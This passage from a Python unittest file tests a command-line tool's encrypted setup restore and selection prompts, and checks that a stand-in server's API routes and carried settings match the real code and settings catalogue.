        code, said = self.talk(["setup", "restore"], (r"passphrase.*: ", PHRASE), (r"\[y/N\] ", "n"))
        self.assertIn("krita", said)
        # An older one can be had too, and a number that is not there is none.
        self.site.setups.insert(0, {"createdAt": "2026-12-25T08:00:00.000Z", "ciphertext": base64.b64encode(b"junk").decode()})
        code, said = self.talk(["setup", "show", "--account"], (r"Which one\? \[1\] ", "2"), (r"passphrase.*: ", PHRASE))
        self.assertEqual(code, 0, said)
        self.assertIn('"krita"', said)
        for no in ("3", "0", "-1", "x"):
            self.assertIn("none with that number", self.talk(["setup", "restore"], (r"Which one\? \[1\] ", no))[1])


class Doors(Case):
    def test_his_doors_are_his(self):
        """What the stand-in answers is there in Virgil's real code, and what is carried is in his catalogue."""
        with open(f"{agents.GUIDE}/main.mjs") as f:
            main = f.read()
        for door in ("GET /api/catalogue", "POST /api/values", "GET /api/pending", "POST /api/preview", "POST /api/keep"):
            self.assertIn(f'"{door}"', main)
        with open(os.environ["CATALOGUE"]) as f:
            known = {s["id"]: s for s in json.load(f)["settings"]}
        with open(os.environ["SETUPS"]) as f:
            carried = json.loads(re.search(r"^LOOK = (\[.*\])$", f.read(), re.M)[1])
        for i in carried:
            self.assertIn(i, known)
            self.assertNotEqual(known[i].get("level"), "system")
            self.assertFalse(known[i].get("confirm") or known[i].get("action") or known[i].get("keep") is False, i)


if __name__ == "__main__":
    unittest.main(verbosity=2)
